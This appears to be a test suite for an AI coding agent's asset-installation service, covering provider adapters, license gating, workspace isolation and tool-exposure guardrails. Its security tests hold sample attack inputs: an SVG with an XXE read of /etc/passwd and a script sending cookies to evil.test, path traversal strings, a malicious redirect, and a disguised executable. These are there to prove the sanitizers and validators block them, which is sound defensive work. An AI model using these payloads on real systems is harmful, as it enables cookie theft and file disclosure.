import assert from "node:assert/strict";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import test from "node:test";

import { ensureWorkspace } from "../test-dist/local-workspace.mjs";
import {
  CuratedAndUploadsAdapter,
  EREN_SYSTEM_PROMPT,
  GoogleFontsProviderAdapter,
  IconifyProviderAdapter,
  OpenverseProviderAdapter,
  PolyHavenProviderAdapter,
  ShadcnRegistryAdapter,
  VisualFoundryService,
  assertSafeFoundryTargetPath,
  buildLicenseSnapshot,
  evaluateLicenseForInstall,
  executeErenToolCall,
  foundrySafeHttpsGet,
  getErenFunctionDeclarations,
  isMutatingTool,
  isSimpleConversationalPrompt,
  sanitizeSvgContent,
  startErenSession,
  validateLottieJson,
  visualFoundryService,
} from "../test-dist/eren.mjs";

// Helper to verify workspace directory stays empty
async function listDirSafe(dir) {
  try {
    return await fs.readdir(dir);
  } catch {
    return [];
  }
}

// ============================================================================
// 1. REAL — Live External Provider Integrations & Normalization
// ============================================================================

test("REAL: Iconify live search + per-collection license preservation + sanitized SVG fetch", async () => {
  const iconify = new IconifyProviderAdapter();
  const res = await iconify.search("home", { limit: 10 });
  assert.equal(res.status, "ok", `Iconify search failed: ${res.error}`);
  assert.ok(res.items.length > 0, "Expected live Iconify search results");

  const first = res.items[0];
  assert.equal(first.provider_id, "iconify");
  assert.ok(first.asset_id.startsWith("iconify:"));
  assert.equal(first.asset_type, "icon");
  assert.equal(first.format, "svg");
  assert.ok(first.source_url);
  assert.ok(first.license_id && first.license_id !== "unknown");
  assert.ok(first.metadata_updated_at);

  // Verify distinct collections preserve distinct SPDX licenses (ISC vs Apache-2.0)
  const [lucideIcon, materialIcon] = await Promise.all([
    iconify.getAsset("lucide:home"),
    iconify.getAsset("mdi:home"),
  ]);
  assert.ok(lucideIcon, "Expected lucide:home from live Iconify API");
  assert.ok(materialIcon, "Expected mdi:home from live Iconify API");
  assert.equal(lucideIcon.license_id, "ISC");
  assert.equal(materialIcon.license_id, "Apache-2.0");
  assert.ok(lucideIcon.preview_svg && lucideIcon.preview_svg.startsWith("<svg"));
  assert.ok(lucideIcon.integrity_hash);
});

test("REAL: Google Fonts live metadata search + license + CSS2 generation", async () => {
  const gf = new GoogleFontsProviderAdapter();
  const res = await gf.search("Inter", { limit: 5 });
  assert.equal(res.status, "ok", `Google Fonts failed: ${res.error}`);
  assert.ok(res.items.length > 0);
  const inter = res.items.find((i) => i.title.toLowerCase() === "inter") ?? res.items[0];
  assert.equal(inter.provider_id, "google_fonts");
  assert.equal(inter.asset_type, "font");
  assert.equal(inter.license_id, "OFL-1.1");
  assert.equal(inter.commercial_use, true);
  assert.ok(inter.download_reference?.includes("fonts.googleapis.com/css2"));

  const dl = await gf.getDownloadReference(inter.provider_asset_id);
  assert.ok(dl && dl.files.length === 1);
  assert.ok(dl.files[0].content?.includes("@import url("));
});

test("REAL: shadcn/ui live registry JSON search + component detail & safety inspection", async () => {
  const shadcn = new ShadcnRegistryAdapter();
  const res = await shadcn.search("button", { limit: 5 });
  assert.equal(res.status, "ok", `shadcn registry failed: ${res.error}`);
  const btn = res.items.find((i) => i.provider_asset_id === "button");
  assert.ok(btn, "Expected 'button' component from live ui.shadcn.com registry");
  assert.equal(btn.asset_type, "ui_component");
  assert.equal(btn.license_id, "MIT");

  const dl = await shadcn.getDownloadReference("button");
  assert.ok(dl && dl.files.length > 0);
  assert.ok(dl.files[0].content?.includes("Button"));
  assert.ok(dl.integrity_hash);
});

test("REAL: Openverse live API search with commercial license filter & attribution normalization", async () => {
  const ov = new OpenverseProviderAdapter();
  const res = await ov.search("ocean", { limit: 4, license_policy: "commercial_safe" });
  // Openverse may occasionally rate-limit anonymous calls (429); assert honest handling
  assert.ok(res.status === "ok" || res.status === "rate_limited", `Unexpected Openverse status: ${res.status} ${res.error}`);
  if (res.status === "ok") {
    assert.ok(res.items.length > 0);
    for (const item of res.items) {
      assert.equal(item.provider_id, "openverse");
      assert.equal(item.commercial_use, true);
      assert.ok(item.license_id && item.license_id !== "unknown");
      assert.ok(item.source_url);
    }
  }
});

test("REAL: Curated first-party assets + bundled MIT Lottie pack + Poly Haven disabled stub", async () => {
  const curated = new CuratedAndUploadsAdapter();
  const lotties = await curated.search("loading", { asset_types: ["animation"] });
  assert.equal(lotties.status, "ok");
  assert.ok(lotties.items.length > 0, "Expected bundled MIT Lottie animations");
  assert.equal(lotties.items[0].license_id, "MIT");
  assert.equal(lotties.items[0].format, "lottie-json");

  const polyhaven = new PolyHavenProviderAdapter();
  const status = await polyhaven.getProviderStatus();
  assert.equal(status.enabled, false);
  assert.equal(status.status, "disabled");
});

// ============================================================================
// 2. REAL — End-to-End Human -> Eren -> Plan -> Apply -> Provenance Vertical Slice
// ============================================================================

test("REAL: End-to-end Discover -> Attach (0 writes) -> Eren context -> plan (0 writes) -> apply -> notices & provenance", async () => {
  const userId = `vf-e2e-user-${Date.now()}`;
  const projectId = `vf-e2e-proj-${Date.now()}`;
  const workspaceRoot = await ensureWorkspace(userId, projectId);

  // Seed minimal package.json so stack detector identifies React + Tailwind
  await fs.writeFile(
    path.join(workspaceRoot, "package.json"),
    JSON.stringify({
      name: "vf-e2e-app",
      dependencies: { react: "^19.0.0", tailwindcss: "^4.0.0" },
    }),
    "utf8",
  );

  // 1. Save Project Design Brief
  const brief = await visualFoundryService.upsertDesignBrief(userId, projectId, {
    visual_style: "Minimal dark engineering SaaS",
    brand_personality: "Crisp and authoritative",
    color_palette: ["#09090b", "#18181b", "#38bdf8"],
    typography_direction: "Inter + JetBrains Mono",
    icon_style: "Lucide 1.5px monochrome",
  });
  assert.equal(brief.visual_style, "Minimal dark engineering SaaS");

  // 2. Attach real live Iconify icon + curated first-party React section
  const filesBeforeAttach = await listDirSafe(workspaceRoot);
  const att1 = await visualFoundryService.attachAssetToProject({
    userId,
    projectId,
    assetId: "iconify:lucide:rocket",
    intendedRole: "Navigation icon",
    intendedUsage: "Launch button icon in header",
  });
  const att2 = await visualFoundryService.attachAssetToProject({
    userId,
    projectId,
    assetId: "cosmic_curated:editorial-hero-split-section",
    intendedRole: "Hero section",
    intendedUsage: "Primary landing hero",
  });
  assert.equal(att1.scope, "project");
  assert.equal(att2.intended_role, "Hero section");

  // Confirm Attach made ZERO workspace writes
  const filesAfterAttach = await listDirSafe(workspaceRoot);
  assert.deepEqual(filesAfterAttach, filesBeforeAttach);

  // 3. Verify compact Eren context payload contains Design DNA + attached assets (not giant file payloads)
  const erenCtx = await visualFoundryService.buildErenVisualFoundryContext({
    userId,
    projectId,
  });
  assert.ok(erenCtx.includes("[COSMIC VISUAL FOUNDRY CONTEXT"));
  assert.ok(erenCtx.includes("iconify:lucide:rocket"));
  assert.ok(erenCtx.includes("Navigation icon"));
  assert.ok(erenCtx.includes("Minimal dark engineering SaaS"));
  assert.ok(erenCtx.length < 4000, "Eren Visual Foundry context must stay compact");

  // 4. Verify all 5 Visual Foundry tools are declared and only apply_visual_install is mutating
  const declNames = getErenFunctionDeclarations().map((d) => d.name);
  for (const tool of [
    "search_visual_assets",
    "get_visual_asset",
    "list_attached_assets",
    "plan_visual_install",
    "apply_visual_install",
  ]) {
    assert.ok(declNames.includes(tool), `Expected tool '${tool}' in Eren declarations`);
  }
  assert.equal(isMutatingTool("search_visual_assets"), false);
  assert.equal(isMutatingTool("get_visual_asset"), false);
  assert.equal(isMutatingTool("list_attached_assets"), false);
  assert.equal(isMutatingTool("plan_visual_install"), false);
  assert.equal(isMutatingTool("apply_visual_install"), true);

  // 5. Execute Eren tools directly through executeErenToolCall
  const session = {
    id: `vf-sess-${Date.now()}`,
    ownerId: userId,
    workspaceOwnerId: userId,
    workspaceId: `ws-${projectId}`,
    projectId,
    task: "Integrate attached visual assets into the landing page",
    model: "gemini-2.5-flash",
    status: "running",
    turn: 1,
    maxTurns: 8,
    changedFiles: [],
    readFilesInRun: [],
    events: [],
    plan: [],
    createdAt: new Date().toISOString(),
    updatedAt: new Date().toISOString(),
  };
  const readSet = new Set();

  const listed = await executeErenToolCall({
    session,
    toolName: "list_attached_assets",
    args: {},
    readSet,
    onEvent: () => {},
  });
  assert.equal(listed.ok, true);
  assert.equal(listed.result.count, 2);

  // Dry-run plan (must NOT write any files)
  const planned = await executeErenToolCall({
    session,
    toolName: "plan_visual_install",
    args: {
      asset_ids: ["iconify:lucide:rocket", "cosmic_curated:editorial-hero-split-section"],
      intended_usage: "Hero and navigation",
    },
    readSet,
    onEvent: () => {},
  });
  assert.equal(planned.ok, true);
  assert.equal(planned.result.dry_run, true);
  const plan = planned.result.plan;
  assert.equal(plan.can_apply, true);
  assert.ok(plan.plan_id.startsWith("vfplan_"));
  assert.equal(plan.detected_stack.framework, "react");
  assert.equal(plan.detected_stack.has_tailwind, true);

  // Confirm dry-run wrote ZERO files
  const filesAfterPlan = await listDirSafe(workspaceRoot);
  assert.deepEqual(filesAfterPlan, filesBeforeAttach);

  // Apply install plan
  const applied = await executeErenToolCall({
    session,
    toolName: "apply_visual_install",
    args: { plan_id: plan.plan_id },
    readSet,
    onEvent: () => {},
  });
  assert.equal(applied.ok, true);
  assert.equal(applied.result.notices_updated, true);
  assert.ok(applied.result.written_files.includes("src/assets/icons/lucide-rocket.svg"));
  assert.ok(applied.result.written_files.includes("src/components/sections/EditorialHeroSplit.tsx"));
  assert.ok(applied.result.written_files.includes("THIRD_PARTY_NOTICES.md"));

  // Verify actual files on disk + attribution content + provenance records
  const installedSvg = await fs.readFile(
    path.join(workspaceRoot, "src/assets/icons/lucide-rocket.svg"),
    "utf8",
  );
  assert.ok(installedSvg.startsWith("<svg") && !installedSvg.includes("<script"));

  const notices = await fs.readFile(path.join(workspaceRoot, "THIRD_PARTY_NOTICES.md"), "utf8");
  assert.ok(notices.includes("iconify:lucide:rocket"));
  assert.ok(notices.includes("ISC"));

  const provenance = await visualFoundryService.listProjectProvenance(userId, projectId);
  assert.equal(provenance.length, 2);
  assert.ok(provenance.some((p) => p.asset_id === "iconify:lucide:rocket"));
});

// ============================================================================
// 3. SECURITY — SVG XSS, Oversized Lottie, Path Traversal, SSRF/Allowlist, License Gate
// ============================================================================

test("SECURITY: SVG sanitizer strips scripts, event handlers, foreignObject, javascript: URIs, and XXE DTD", () => {
  const maliciousSvg = `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" viewBox="0 0 24 24">
  <script>fetch('https://evil.test/?c='+document.cookie)</script>
  <foreignObject width="20" height="20"><iframe src="https://evil.test"></iframe></foreignObject>
  <a href="javascript:alert(2)"><path d="M0 0h24v24H0z" onclick="evil()"/></a>
  <use href="https://evil.test/steal.svg#x"/>
</svg>`;

  const res = sanitizeSvgContent(maliciousSvg);
  assert.equal(res.ok, true);
  assert.ok(!res.sanitized.includes("<script"));
  assert.ok(!res.sanitized.includes("<foreignObject"));
  assert.ok(!res.sanitized.includes("<iframe"));
  assert.ok(!res.sanitized.includes("onload="));
  assert.ok(!res.sanitized.includes("onclick="));
  assert.ok(!res.sanitized.includes("javascript:"));
  assert.ok(!res.sanitized.includes("DOCTYPE"));
  assert.ok(!res.sanitized.includes("ENTITY"));
  assert.ok(!res.sanitized.includes("https://evil.test"));
  assert.ok(res.sanitized.includes("<path"));
});

test("SECURITY: Oversized Lottie JSON (>512KB) and script-bearing Lottie JSON are rejected", () => {
  const hugePayload = JSON.stringify({
    v: "5.9.0",
    fr: 60,
    ip: 0,
    op: 60,
    w: 100,
    h: 100,
    layers: [{ nm: "x".repeat(600_000) }],
  });
  const hugeRes = validateLottieJson(hugePayload);
  assert.equal(hugeRes.ok, false);
  assert.match(hugeRes.error || "", /exceeds maximum/i);

  const scriptPayload = JSON.stringify({
    v: "5.9.0",
    fr: 60,
    ip: 0,
    op: 60,
    w: 100,
    h: 100,
    layers: [{ x: "eval('malicious()')" }],
  });
  const scriptRes = validateLottieJson(scriptPayload);
  assert.equal(scriptRes.ok, false);
  assert.match(scriptRes.error || "", /disallowed script/i);
});

test("SECURITY: Path traversal, unapproved host, and unsafe redirect to private/unapproved host are blocked", async () => {
  assert.throws(() => assertSafeFoundryTargetPath("../../etc/passwd"), /path traversal|Unsafe/i);
  assert.throws(() => assertSafeFoundryTargetPath("/etc/passwd"), /absolute paths|Unsafe/i);
  assert.throws(() => assertSafeFoundryTargetPath(".env.local"), /Protected|Unsafe/i);
  assert.throws(() => assertSafeFoundryTargetPath("src/payload.sh"), /Protected|executable/i);

  await assert.rejects(
    () => foundrySafeHttpsGet("https://evil.unapproved-host.example/asset.svg"),
    /unapproved remote host/i,
  );

  await assert.rejects(
    () => foundrySafeHttpsGet("http://api.iconify.design/search?query=home"),
    /non-HTTPS/i,
  );

  // Simulate an approved host redirecting to an unapproved host (must be blocked on redirect hop)
  await assert.rejects(
    () =>
      foundrySafeHttpsGet("https://api.iconify.design/search?query=test", {
        hooks: {
          lookupAll: async () => [{ address: "104.21.10.10", family: 4 }],
          performHttpsGet: async () => ({
            statusCode: 302,
            headers: { location: "https://internal.evil.example/steal" },
            body: Buffer.alloc(0),
            truncatedByBytes: false,
          }),
        },
      }),
    /unapproved remote host/i,
  );
});

test("SECURITY & FIXTURE: Unknown and non-commercial licenses block automatic installation", () => {
  const unknownCheck = evaluateLicenseForInstall({
    asset_id: "fixture:mystery",
    title: "Mystery Graphic",
    license_id: "unknown",
    license_url: null,
    attribution_required: true,
    commercial_use: null,
    modification_allowed: null,
    redistribution_allowed: null,
    license_verified_at: null,
  });
  assert.equal(unknownCheck.permitted, false);
  assert.match(unknownCheck.reason || "", /unknown or unverified/i);

  const ncCheck = evaluateLicenseForInstall({
    asset_id: "fixture:nc-photo",
    title: "Non-Commercial Photo",
    license_id: "CC-BY-NC-4.0",
    license_url: "https://creativecommons.org/licenses/by-nc/4.0/",
    attribution_required: true,
    commercial_use: false,
    modification_allowed: true,
    redistribution_allowed: true,
    license_verified_at: new Date().toISOString(),
  });
  assert.equal(ncCheck.permitted, false);
  assert.match(ncCheck.reason || "", /restricts commercial use/i);
});

// ============================================================================
// 4. FIXTURE — Provider Failures, Conflicts, Uploads & Cross-User Isolation
// ============================================================================

test("FIXTURE: Provider failure/rate-limit resilience, file conflict handling, dependency conflict detection, and cross-user isolation", async () => {
  const nowIso = new Date().toISOString();
  const fixtureAsset = {
    asset_id: "fixture_ok:hero-card",
    provider_id: "fixture_ok",
    provider_asset_id: "hero-card",
    title: "Fixture Hero Card",
    description: "Fixture test component",
    asset_type: "ui_component",
    category: "components",
    tags: ["fixture", "react"],
    preview_url: null,
    source_url: "https://example.com/hero-card",
    download_reference: "fixture:hero-card",
    format: "tsx",
    dimensions: null,
    framework_compatibility: ["react"],
    dependencies: ["lottie-web"],
    version: "1.0.0",
    creator: "Fixture Author",
    license_id: "MIT",
    license_url: "https://opensource.org/licenses/MIT",
    attribution_required: true,
    commercial_use: true,
    modification_allowed: true,
    redistribution_allowed: true,
    license_verified_at: nowIso,
    integrity_hash: "abc123",
    metadata_updated_at: nowIso,
  };

  const failingAdapter = {
    providerId: "fixture_down",
    name: "Rate Limited Source",
    kind: "external_api",
    supportedTypes: ["ui_component"],
    enabled: true,
    baseUrl: null,
    policyNotes: "Fixture rate-limited provider",
    search: async () => ({
      provider_id: "fixture_down",
      items: [],
      status: "rate_limited",
      error: "429 Too Many Requests",
    }),
    getAsset: async () => null,
    getLicense: async () => null,
    getDownloadReference: async () => null,
    getProviderStatus: async () => ({
      provider_id: "fixture_down",
      name: "Rate Limited Source",
      kind: "external_api",
      enabled: true,
      status: "degraded",
      supported_types: ["ui_component"],
      base_url: null,
      policy_notes: "Fixture",
      last_checked_at: nowIso,
    }),
  };

  const okAdapter = {
    providerId: "fixture_ok",
    name: "Healthy Fixture Source",
    kind: "registry",
    supportedTypes: ["ui_component"],
    enabled: true,
    baseUrl: null,
    policyNotes: "Healthy fixture",
    search: async () => ({ provider_id: "fixture_ok", items: [fixtureAsset], status: "ok" }),
    getAsset: async (id) => (id === "hero-card" ? fixtureAsset : null),
    getLicense: async () => buildLicenseSnapshot(fixtureAsset),
    getDownloadReference: async () => ({
      asset_id: fixtureAsset.asset_id,
      format: "tsx",
      mime_type: "text/typescript",
      files: [
        {
          suggested_path: "src/components/FixtureHeroCard.tsx",
          content: "export function FixtureHeroCard() { return <section>Hero</section>; }\n",
          mime_type: "text/typescript",
          is_binary: false,
        },
      ],
      dependencies: [{ name: "lottie-web", version: "5.12.2" }],
      integrity_hash: "abc123",
    }),
    getProviderStatus: async () => ({
      provider_id: "fixture_ok",
      name: "Healthy Fixture Source",
      kind: "registry",
      enabled: true,
      status: "healthy",
      supported_types: ["ui_component"],
      base_url: null,
      policy_notes: "Healthy fixture",
      last_checked_at: nowIso,
    }),
  };

  const svc = new VisualFoundryService([failingAdapter, okAdapter]);
  const searchRes = await svc.searchCatalog({ query: "hero", category: "components" });
  assert.equal(searchRes.items.length, 1);
  assert.ok(searchRes.provider_results.some((r) => r.provider_id === "fixture_down" && r.status === "rate_limited"));

  const userA = `vf-iso-a-${Date.now()}`;
  const userB = `vf-iso-b-${Date.now()}`;
  const projectA = `vf-iso-proj-${Date.now()}`;
  const wsA = await ensureWorkspace(userA, projectA);

  // Seed conflicting file AND conflicting dependency major version (lottie-web@4.1.0 vs 5.12.2)
  await fs.mkdir(path.join(wsA, "src/components"), { recursive: true });
  await fs.writeFile(path.join(wsA, "src/components/FixtureHeroCard.tsx"), "// existing\n", "utf8");
  await fs.writeFile(
    path.join(wsA, "package.json"),
    JSON.stringify({ name: "conflict-test", dependencies: { react: "^19.0.0", "lottie-web": "^4.1.0" } }),
    "utf8",
  );

  const plan = await svc.planVisualInstall({
    userId: userA,
    projectId: projectA,
    assetIds: ["fixture_ok:hero-card"],
  });
  assert.equal(plan.conflicts.length, 1);
  assert.equal(plan.dependencies[0].conflict, true);

  // Applying without overwriteConflicts must reject
  await assert.rejects(
    () => svc.applyVisualInstall({ userId: userA, projectId: projectA, planId: plan.plan_id }),
    /existing-file conflict/i,
  );

  // Applying with overwriteConflicts=true succeeds
  const applied = await svc.applyVisualInstall({
    userId: userA,
    projectId: projectA,
    planId: plan.plan_id,
    overwriteConflicts: true,
  });
  assert.equal(applied.ok, true);

  // Cross-user isolation on attachments & private uploads
  await visualFoundryService.attachAssetToProject({
    userId: userA,
    projectId: projectA,
    assetId: "cosmic_curated:cosmic-grid-aurora-bg",
    intendedRole: "Background",
  });
  await assert.rejects(
    () => visualFoundryService.listProjectAttachments(userB, projectA),
    /Access denied/i,
    "User B must be denied access to User A's project attachments",
  );

  // Private upload validation: reject disguised binary, accept sanitized SVG, isolate from User B
  await assert.rejects(
    () =>
      visualFoundryService.uploadUserAsset({
        userId: userA,
        projectId: projectA,
        filename: "malware.png",
        contentBase64: Buffer.from("MZ\x90\x00not-a-png").toString("base64"),
      }),
    /Unsupported or unrecognized/i,
  );

  const uploaded = await visualFoundryService.uploadUserAsset({
    userId: userA,
    projectId: projectA,
    filename: "brand-mark.svg",
    title: "Brand Mark",
    contentBase64: Buffer.from(
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><script>alert(1)</script><circle cx="12" cy="12" r="8"/></svg>',
    ).toString("base64"),
  });
  assert.ok(uploaded.asset_id.startsWith("user_upload:"));
  assert.ok(uploaded.preview_svg && !uploaded.preview_svg.includes("<script"));

  // User B must NOT be able to resolve User A's private upload
  const crossUserUpload = await visualFoundryService.getAssetById(uploaded.asset_id, {
    ownerId: userB,
    projectId: projectA,
  });
  assert.equal(crossUserUpload, null);
});

// ============================================================================
// 5. BEHAVIORAL REGRESSION — Conversational Guardrails + Actionable Workflow
// ============================================================================

test("REAL: Conversational guardrails preserve 0 tool calls on greetings/capabilities/non-actionable ideas, while actionable prompts get full Visual Foundry tools", async () => {
  // User intent / conversational guardrail must remain higher precedence than Visual Foundry guidance
  assert.ok(
    EREN_SYSTEM_PROMPT.indexOf("3. USER INTENT CLASSIFICATION") <
      EREN_SYSTEM_PROMPT.indexOf("15. COSMIC VISUAL FOUNDRY AND DESIGN DNA"),
  );

  const conversationalPrompts = [
    "Hlo",
    "Hi Eren",
    "How are you?",
    "What can you do?",
    "I have an idea for a website",
  ];

  for (const prompt of conversationalPrompts) {
    assert.equal(
      isSimpleConversationalPrompt(prompt),
      true,
      `Expected conversational guardrail to trigger for '${prompt}'`,
    );

    const userId = `vf-guard-${Date.now()}-${Math.random().toString(36).slice(2, 6)}`;
    const projectId = `vf-guard-proj-${Date.now()}`;
    const wsRoot = await ensureWorkspace(userId, projectId);

    let seenToolCount = -1;
    const mockClient = {
      async generateTurn({ tools }) {
        seenToolCount = Array.isArray(tools) ? tools.length : 0;
        return {
          content: {
            role: "model",
            parts: [{ text: "Hello! Tell me what you have in mind and how you want to build it." }],
          },
          usage: { inputTokens: 100, outputTokens: 14, totalTokens: 114 },
        };
      },
    };

    const started = await startErenSession({
      ownerId: userId,
      projectId,
      task: prompt,
      model: "gemini-2.5-flash-lite",
      modelClient: mockClient,
      skipRateLimit: true,
    });
    const result = await started.completionPromise;
    assert.equal(result.status, "completed");
    assert.equal(seenToolCount, 0, `Expected 0 tools exposed for '${prompt}'`);
    const toolEvents = result.events.filter((e) =>
      ["tool_started", "tool_completed", "tool_failed", "file_changed"].includes(e.type),
    );
    assert.equal(toolEvents.length, 0, `Expected 0 tool events for '${prompt}'`);
    assert.equal(result.changedFiles.length, 0, `Expected 0 file changes for '${prompt}'`);
    assert.deepEqual(await listDirSafe(wsRoot), [], `Expected workspace untouched for '${prompt}'`);
  }

  // Actionable prompt MUST NOT be blocked by conversational guardrail and MUST receive Visual Foundry tools
  const actionable = "Build me a portfolio website";
  assert.equal(isSimpleConversationalPrompt(actionable), false);

  const userId = `vf-act-${Date.now()}`;
  const projectId = `vf-act-proj-${Date.now()}`;
  await ensureWorkspace(userId, projectId);

  let exposedNames = [];
  const mockClient = {
    async generateTurn({ tools }) {
      exposedNames = (tools?.[0]?.functionDeclarations ?? []).map((d) => d.name);
      return {
        content: {
          role: "model",
          parts: [{ text: "Ready to design and build your portfolio website." }],
        },
        usage: { inputTokens: 120, outputTokens: 12, totalTokens: 132 },
      };
    },
  };
  const startedAct = await startErenSession({
    ownerId: userId,
    projectId,
    task: actionable,
    model: "gemini-2.5-flash",
    modelClient: mockClient,
    skipRateLimit: true,
  });
  await startedAct.completionPromise;
  assert.ok(exposedNames.includes("search_visual_assets"));
  assert.ok(exposedNames.includes("plan_visual_install"));
  assert.ok(exposedNames.includes("apply_visual_install"));
});
